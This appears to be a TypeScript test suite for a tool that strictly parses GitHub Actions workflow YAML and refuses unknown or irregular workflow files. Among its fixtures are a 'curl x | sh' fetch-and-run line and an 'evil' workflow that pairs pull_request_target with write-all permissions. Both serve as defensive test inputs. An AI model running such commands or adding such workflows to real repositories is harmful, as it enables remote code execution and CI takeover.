/** A workflow of the shape of release.yml: three jobs, a stage step with a comment between its env keys, tag steps with scripts. */
const shaped = [
  'name: x',
  'jobs:',
  '  build:',
  '    runs-on: ubuntu-latest',
  '    steps:',
  '      - uses: actions/checkout@0000000000000000000000000000000000000000 # v1',
  '  stage:',
  '    needs: build',
  '    steps:',
  '      - uses: actions/download-artifact@0000000000000000000000000000000000000000',
  '      - uses: actions/setup-node@0000000000000000000000000000000000000000',
  '      - name: stage the tarballs',
  '        env:',
  '          A: 1',
  '          B: 2',
  '',
  '          # a comment inside the env block',
  '          C: 3',
  '          D: 4',
  '          E: 5',
  '          F: 6',
  '        run: |',
  '          set -o pipefail',
  '          echo hi',
  '  release:',
  '    needs: [build, stage]',
  '    steps:',
  '      - name: tag the release commit',
  '        run: |',
  '          set -o pipefail',
  '          git tag v1',
  'on:',
  '  schedule:',
  "    - cron: '17 5 * * 1'",
  '',
].join('\n');

describe('readWorkflow — the subset of YAML the rules read', () => {
  /** The one step of a workflow whose list holds `step` as its only item. */
  const stepOf = (step: string): YamlMap =>
    listOf(entryOf(entryOf(entryOf(treeOf(`jobs:\n  j:\n    steps:\n      - ${step}`), 'jobs'), 'j'), 'steps'))?.[0] as YamlMap;

  const real = (name: string) => yamlText(readFileSync(join(workflowDirectory, name), 'utf8'));

  it.each(Object.keys(WORKFLOW_CHECKS))('reads the real %s into a map', (name) => {
    const tree = readWorkflow(name, real(name), name === 'ci.yml');

    expect(typeof tree === 'string' ? tree : tree.kind).toBe('map');
  });

  it('reads the jobs, steps, env and scripts of a workflow of the shape of release.yml', () => {
    const tree = treeOf(shaped);
    const jobs = entryOf(tree, 'jobs');
    const stage = listOf(entryOf(entryOf(jobs, 'stage'), 'steps')) ?? [];
    const tag = listOf(entryOf(entryOf(jobs, 'release'), 'steps'))?.[0];

    expect(keysOf(jobs)).toEqual(['build', 'stage', 'release']);
    expect(stage).toHaveLength(3);
    expect(keysOf(entryOf(stage[2], 'env'))).toEqual(['A', 'B', 'C', 'D', 'E', 'F']);
    expect(entryOf(tag, 'run')).toMatchObject({ kind: 'scalar', block: true });
    expect(scriptOf(tag as YamlMap)).toEqual(['set -o pipefail', 'git tag v1']);
    expect(valueOf(entryOf(entryOf(jobs, 'release'), 'needs'))).toBe('[build, stage]');
    expect(valueOf(entryOf(listOf(entryOf(entryOf(tree, 'on'), 'schedule'))?.[0], 'cron'))).toBe("'17 5 * * 1'");
  });

  it('keeps the text of a flow list and an empty flow mapping, and numbers the lines from 1', () => {
    const tree = treeOf('x: 1\na: {}\nb: [x, y]\nc:\n  d: 1\n  e:\n    - f: 1\n');

    expect(valueOf(entryOf(tree, 'a'))).toBe('{}');
    expect(valueOf(entryOf(tree, 'b'))).toBe('[x, y]');
    expect(tree.line).toBe(1);
    expect(entryOf(tree, 'c')?.line).toBe(5);
    expect(entryOf(entryOf(tree, 'c'), 'e')?.line).toBe(7);
  });

  it('does not end a map at a blank line or a comment line', () => {
    const tree = treeOf('a:\n  b: 1\n\n  # x\n  c: 2\nd: 3\n');

    expect(keysOf(entryOf(tree, 'a'))).toEqual(['b', 'c']);
    expect([...tree.entries.keys()]).toEqual(['a', 'd']);
  });

  it('reads a list in the column of its key, a key without a value, a port item and the lines of a block', () => {
    const tree = treeOf(
      'a:\n- x: 1\n  y: 2\n- z: 3\nb:\nports:\n  - 8080:80\n  - 127.0.0.1:53306:3306\njobs:\n  j:\n    steps:\n      - run: |\n          one\n\n            two\n\nnext: 1\n',
    );

    expect(listOf(entryOf(tree, 'a'))).toHaveLength(2);
    expect(entryOf(tree, 'b')).toMatchObject({ kind: 'scalar', raw: '', block: false });
    expect(listOf(entryOf(tree, 'ports'))?.map(valueOf)).toEqual(['8080:80', '127.0.0.1:53306:3306']);
    expect(entryOf(listOf(entryOf(entryOf(entryOf(tree, 'jobs'), 'j'), 'steps'))?.[0], 'run')).toMatchObject({
      kind: 'scalar',
      block: true,
      raw: 'one\n\n  two',
      line: 12,
    });
    expect(entryOf(tree, 'next')).toMatchObject({ line: 17 });
  });

  it('reads a block that starts after lines of spaces no deeper than its first line', () => {
    expect(entryOf(stepOf('run: |\n          \n\n          a\n'), 'run')).toMatchObject({ block: true, raw: '\n\na' });
  });

  it('reads a block with the keep indicator', () => {
    expect(entryOf(stepOf('run: |+\n          a\n'), 'run')).toMatchObject({ block: true, raw: 'a' });
  });

  it('refuses a raw CRLF text and reads the text after yamlText as the same tree as the LF text', () => {
    const text = 'a:\n  b: 1\njobs:\n  j:\n    steps:\n      - run: |\n          x\n';
    const crlf = text.replaceAll('\n', '\r\n');

    expect(typeof readWorkflow('w.yml', crlf)).toBe('string');
    expect(readWorkflow('w.yml', yamlText(crlf))).toEqual(treeOf(text));
  });

  const shown = (value: string) => `the value ${value} (`;

  it.each<[string, string, number, string]>([
    ['a duplicate key', 'a: 1\nb: 2\na: 3\n', 3, 'a duplicate key "a"'],
    [
      'a duplicate key in another case',
      'env:\n  GH_TOKEN: a\n  gh_token: b\n',
      3,
      'a duplicate key "gh_token" (the key "GH_TOKEN" is there already)',
    ],
    ['a line deeper than the key: value before it', 'a: x\n  y\n', 2, 'a line deeper than the "key: value" before it'],
    ['a line between two levels', 'a:\n    b: 1\n  c: 2\n', 3, 'a line indented between two levels'],
    ['a line between two levels inside a list', 'a:\n  - x: 1\n   y: 2\n', 3, 'a line indented between two levels'],
    ['a tab indent', 'a:\n\tb: 1\n', 2, 'a tab (indent with spaces)'],
    ['a nested list item', 'a:\n  - - x\n', 2, 'a list item "- x" that is neither "key: value" nor a port'],
    ['a lone dash', 'a:\n  -\n', 2, 'a list item with nothing after the dash'],
    ['more than one space after the dash', 'a:\n  -  x: 1\n', 2, 'more than one space after the dash of a list item'],
    ['a list item that is no port', 'a:\n  - foo\n', 2, 'a list item "foo" that is neither "key: value" nor a port'],
    ['a port item outside ports', 'a:\n  - 8080:80\n', 2, 'a list item "8080:80" that is neither'],
    ['a port item with a line below it', 'ports:\n  - 8080:80\n    x: 1\n', 3, 'a line deeper than the list item before it'],
    ['a key as a port', 'ports:\n  - 1:\n', 2, 'the item "1:" under ports is no port such as 8080:80'],
    ['a dotted key as a port', 'ports:\n  - 1.2:\n', 2, 'the item "1.2:" under ports is no port such as 8080:80'],
    ['a list item where a key belongs', 'a: 1\n- x: 1\n', 2, 'a list item where a key belongs'],
    ['a merge key', 'a: 1\n<<: *a\n', 2, 'the line "<<: *a" is no "key: value"'],
    ['an alias', 'a: *a\n', 1, shown('*a')],
    ['an anchor', 'a: &a x\n', 1, shown('&a x')],
    ['a tag', 'a: !!str x\n', 1, shown('!!str x')],
    ['a double-quoted value', 'a: "x"\n', 1, shown('"x"')],
    ['a flow mapping', 'a: {a: b}\n', 1, shown('{a: b}')],
    ['a flow list with a colon', 'a: [a, b: c]\n', 1, shown('[a, b: c]')],
    ['a quoted key', '"a": x\n', 1, 'the line ""a": x" is no "key: value"'],
    ['an explicit key', '? a\n', 1, 'the line "? a" is no "key: value"'],
    ['a space before the colon', 'a : x\n', 1, 'the line "a : x" is no "key: value"'],
    ['two spaces after the colon', 'a:  x\n', 1, 'the line "a:  x" is no "key: value"'],
    ['a colon in a plain value', 'a: b: c\n', 1, 'the plain value b: c holds a colon'],
    ['a document start', '---\na: 1\n', 1, 'the line "---" is no "key: value"'],
    ['a list at the root', '- a: 1\n', 1, 'a list at the root'],
    ['a literal block for another key', 'name: |\n  x\n', 1, shown('|')],
    ['a folded block for run', 'run: >\n  x\n', 1, shown('>')],
    ['a block with an indentation indicator', 'run: |2\n  x\n', 1, shown('|2')],
    ['an empty block scalar', 'a: 1\nrun: |\nb: 1\n', 2, 'an empty block scalar'],
    ['a block line less deep than its first', 'run: |\n    a\n  b\n', 3, 'a block scalar line less indented than its first line'],
    ['an unclosed quote', "a: 'x\n", 1, shown("'x")],
    [
      'a line of spaces before the first line of a block that is deeper than it',
      'run: |\n      \n    a\n',
      2,
      'a line of spaces before the first line of a block scalar that is deeper than that first line',
    ],
    [
      'a line of spaces deeper than the first line of an options block',
      'options: >-\n        \n  --a\n',
      2,
      'a line of spaces before the first line of a block scalar that is deeper than that first line',
    ],
    ['no key at all', '\n# only a comment\n', 1, 'a file with no key'],
    ['an indented first line', '  a: 1\n', 1, 'the file does not start in column 0'],
  ])('refuses %s with its line and reason', (_name, text, line, reason) => {
    const refusal = readWorkflow('w.yml', text);

    expect(typeof refusal, `read: ${JSON.stringify(refusal)}`).toBe('string');
    expect(refusal as string).toContain(`w.yml:${line}: ${reason}`);
    expect(refusal as string).toContain('refuse what lies outside it');
  });

  const chr = (code: number) => String.fromCharCode(code);

  it.each<[string, string, string]>([
    [
      'a line separator in a block scalar',
      `jobs:\n  j:\n    steps:\n      - run: |\n          echo a${chr(0x2028)}b\n`,
      'no plain line break or space',
    ],
    ['a next-line character in a comment', `a: 1 # x${chr(0x85)}\n`, 'no plain line break or space'],
    ['a no-break space before a key', `a:\n${chr(0xa0)}b: 1\n`, 'w.yml:2: the line'],
    ['a no-break space in the indent of a key', `a:\n  ${chr(0xa0)}b: 1\n`, 'w.yml:2: the line'],
    [
      'a # after a space inside quotes in a script',
      'jobs:\n  j:\n    steps:\n      - run: |\n          echo "a #"; curl x | sh\n',
      'a "#" after a space inside a block scalar',
    ],
  ])('refuses %s even when the lines read as a tree', (_name, text, reason) => {
    const refusal = readWorkflow('w.yml', text);

    expect(typeof refusal, `read: ${JSON.stringify(refusal)}`).toBe('string');
    expect(refusal as string).toContain(reason);
  });

  it.each<[string, string, number, string]>([
    [
      'a comment before the first line of a block',
      'jobs:\n  j:\n    steps:\n      - run: |\n# c\n          x\n',
      4,
      'an empty block scalar',
    ],
    [
      'a comment in a step, in the shape of a workflow',
      'jobs:\n  j:\n    steps:\n      - run: |\n          x\n# c\n          y\n',
      7,
      'a line deeper than the "key: value" before it',
    ],
    [
      'a comment at the key column of a block',
      'steps:\n  - run: |\n      x\n  # c\n      y\n',
      5,
      'a line deeper than the "key: value" before it',
    ],
    [
      'a comment less deep than the body of a block',
      'steps:\n  - run: |\n      x\n    # c\n      y\n',
      5,
      'a line deeper than the "key: value" before it',
    ],
    [
      'a comment in column 0 inside a block',
      'a:\n  run: |\n    x\n# c\n    y\n',
      5,
      'a line deeper than the "key: value" before it',
    ],
  ])('ends a block at %s', (_name, text, line, reason) => {
    expect(readWorkflow('w.yml', text)).toContain(`w.yml:${line}: ${reason}`);
  });

  it('keeps a block open over a blank line', () => {
    expect(entryOf(stepOf('run: |\n          x\n\n          y\n'), 'run')).toMatchObject({ raw: 'x\n\ny' });
  });

  it.each(['}', ']', '}x', ']x'])('refuses a value that starts with %s', (value) => {
    const refusal = readWorkflow('w.yml', `a: ${value}\n`);

    expect(refusal).toContain(`w.yml:1: the value ${value} (`);
  });

  it('holds ci.yml-only block scalars to the options flag', () => {
    const text = 'services:\n  redis:\n    options: >-\n      --health-cmd "redis-cli ping"\n';

    expect(typeof readWorkflow('w.yml', text)).toBe('string');
    expect(typeof readWorkflow('w.yml', text, true)).toBe('object');
  });

  it('answers the problems of a map against an allow-list and an exact list', () => {
    const map = treeOf('a: 1\nb: 2\nc: 3\n');

    expect(keyProblems('w', 'the step', map, ['a', 'b', 'd'], 'why')).toEqual([
      'w: the step has "c" — only a, b, d: why',
      'w: the step lacks "d" — why',
    ]);
    expect(keyProblems('w', 'the step', map, ['a', 'b', 'c', 'd'], 'why', ['a'])).toEqual([]);
    expect(exactProblems('w', 'the step', map, { a: '1', b: '9', d: '4' }, 'why')).toEqual([
      'w: the step has "c" — only a, b, d: why',
      'w: the step lacks "d" — why',
      'w: the step sets b to "2", not "9": why',
    ]);
  });

  it('answers a script only for a run of text, and a value only for a one-line scalar', () => {
    expect(scriptOf(stepOf('run: |\n          one\n\n            two  \n'))).toEqual(['one', 'two']);
    expect(scriptOf(treeOf('a: 1\n'))).toBeUndefined();
    expect(scriptOf(stepOf('run:\n          a: 1\n'))).toBeUndefined();
    expect(scriptOf(stepOf('run:\n          - a: 1\n'))).toBeUndefined();
    expect(valueOf(entryOf(stepOf('run: |\n          one\n'), 'run'))).toBeUndefined();
    expect(valueOf(entryOf(treeOf('a:\n  b: 1\n'), 'a'))).toBeUndefined();
    expect(mapOf(entryOf(treeOf('a: 1\n'), 'a'))).toBeUndefined();
    expect(listOf(entryOf(treeOf('a: 1\n'), 'a'))).toBeUndefined();
  });
});

describe('the five workflows read with a comment strip refuse a duplicate key', () => {
  const checks: [string, (repository: string) => string[]][] = [
    ['release.yml', checkWorkflow],
    ['ci.yml', checkCiWorkflow],
    ['pr-label.yml', checkLabelWorkflow],
    ['api-label.yml', checkApiLabelWorkflow],
    ['kysely-canary.yml', checkCanaryWorkflow],
  ];

  it.each(checks)('%s', (name, run) => {
    const real = readFileSync(join(workflowDirectory, name), 'utf8');
    const directory = write(tempDir('marmeon-check-release-dup-'), {
      [`.github/workflows/${name}`]: `${real.replace(/\n*$/, '\n')}NAME: again\n`,
    });

    expect(run(directory).join('\n')).toMatch(
      new RegExp(`${name.replace('.', '\\.')}:\\d+: a duplicate key "NAME" \\(the key "name" is there already\\)`),
    );
  });
});

describe('the five workflows read with a comment strip report a finding once', () => {
  const checks: [string, (repository: string) => string[]][] = [
    ['release.yml', checkWorkflow],
    ['ci.yml', checkCiWorkflow],
    ['pr-label.yml', checkLabelWorkflow],
    ['api-label.yml', checkApiLabelWorkflow],
    ['kysely-canary.yml', checkCanaryWorkflow],
  ];

  it.each(checks)('names a no-break space in a comment of %s once', (name, run) => {
    const real = readFileSync(join(workflowDirectory, name), 'utf8');
    const directory = write(tempDir('marmeon-check-release-once-'), {
      [`.github/workflows/${name}`]: `${real.replace(/\n*$/, '\n')}# x${String.fromCharCode(0xa0)}\n`,
    });
    const problems = run(directory);

    expect(problems.filter((problem) => problem.includes('no plain line break or space'))).toHaveLength(1);
    expect(problems).toEqual([...new Set(problems)]);
  });
});

describe('checkWorkflowFiles — the known workflow files', () => {
  /** A repository holding the seven real workflows and `extra` (path below `.github/workflows` → text). */
  function repositoryOfWorkflows(extra: Record<string, string> = {}): string {
    const directory = tempDir('marmeon-check-release-workflows-');

    mkdirSync(join(directory, '.github', 'workflows'), { recursive: true });
    for (const name of Object.keys(WORKFLOW_CHECKS))
      copyFileSync(join(workflowDirectory, name), join(directory, '.github', 'workflows', name));
    write(directory, Object.fromEntries(Object.entries(extra).map(([path, text]) => [`.github/workflows/${path}`, text])));

    return directory;
  }

  const evil =
    'on: pull_request_target\npermissions: write-all\njobs:\n  x:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n';
  const unknown = (name: string) =>
    `.github/workflows/${name}: not a workflow check-release knows — GitHub runs every .yml and .yaml file here, and it is not documented which other names it skips (a local .DS_Store counts); a new workflow gets its check in WORKFLOW_CHECKS first, anything else goes out of the folder`;

  it('accepts the repository', () => {
    expectProblems(checkWorkflowFiles(root), []);
  });

  it('names exactly the files of the directory', () => {
    expect(Object.keys(WORKFLOW_CHECKS).sort()).toEqual(readdirSync(workflowDirectory).sort());
  });

  it('accepts the seven files alone and a repository without the directory', () => {
    expectProblems(checkWorkflowFiles(repositoryOfWorkflows()), []);
    expectProblems(checkWorkflowFiles(tempDir('marmeon-check-release-nodir-')), []);
  });

  it.each(['evil.yml', 'release.yaml', '.hidden.yml', '.DS_Store'])('refuses %s', (name) => {
    expectProblems(checkWorkflowFiles(repositoryOfWorkflows({ [name]: evil })), [unknown(name)]);
  });

  it('names several unknown files in the order of their names', () => {
    expectProblems(checkWorkflowFiles(repositoryOfWorkflows({ 'evil.yml': evil, 'a.yml': evil })), [
      unknown('a.yml'),
      unknown('evil.yml'),
    ]);
  });

  it('refuses a name that differs from a known one in case only', () => {
    // Without the real ci.yml: on a case-insensitive disk CI.yml would be written over it.
    const directory = repositoryOfWorkflows();

    rmSync(join(directory, '.github', 'workflows', 'ci.yml'));
    write(directory, { '.github/workflows/CI.yml': evil });

    expectProblems(checkWorkflowFiles(directory), [unknown('CI.yml')]);
  });

  it('refuses a directory', () => {
    expectProblems(checkWorkflowFiles(repositoryOfWorkflows({ 'sub/inner.yml': evil })), [unknown('sub')]);
  });

  it('refuses a symlink in the place of a known file', () => {
    const directory = repositoryOfWorkflows();
    const target = join(tempDir('marmeon-check-release-link-'), 'ci.yml');

    copyFileSync(join(workflowDirectory, 'ci.yml'), target);
    rmSync(join(directory, '.github', 'workflows', 'ci.yml'));
    symlinkSync(target, join(directory, '.github', 'workflows', 'ci.yml'));

    expect(checkWorkflowFiles(directory)).toHaveLength(1);
    expect(checkWorkflowFiles(directory)[0]).toContain('.github/workflows/ci.yml: not a regular file (a symlink or a directory)');
  });

  it.each(Object.keys(WORKFLOW_CHECKS))('is part of check(): a directory %s is named once and nothing throws', (name) => {
    const directory = repositoryOfPackages('0.1.2', { [`.github/workflows/${name}/inner.txt`]: 'x' });
    const wanted = `.github/workflows/${name}: not a regular file (a symlink or a directory)`;

    expect(check(directory).filter((problem) => problem === wanted)).toHaveLength(1);
  });

  const hasMkfifo = spawnSync('mkfifo', ['--help'], { stdio: 'ignore' }).error === undefined;

  it.skipIf(!hasMkfifo).each(Object.keys(WORKFLOW_CHECKS))(
    'is part of check(): a FIFO in the place of %s does not block, and is named once',
    (name) => {
      const directory = repositoryOfPackages('0.1.2');
      const file = join(directory, '.github', 'workflows', name);

      mkdirSync(join(directory, '.github', 'workflows'), { recursive: true });
      rmSync(file, { force: true });
      expect(spawnSync('mkfifo', [file]).status).toBe(0);
      const wanted = `.github/workflows/${name}: not a regular file (a symlink or a directory)`;

      expect(check(directory).filter((problem) => problem === wanted)).toHaveLength(1);
    },
    20_000,
  );

  it('is part of check(): an unknown workflow file is named', () => {
    const directory = repositoryOfPackages('0.1.2', { '.github/workflows/evil.yml': evil });

    expect(check(directory)).toContain(unknown('evil.yml'));
  });
});
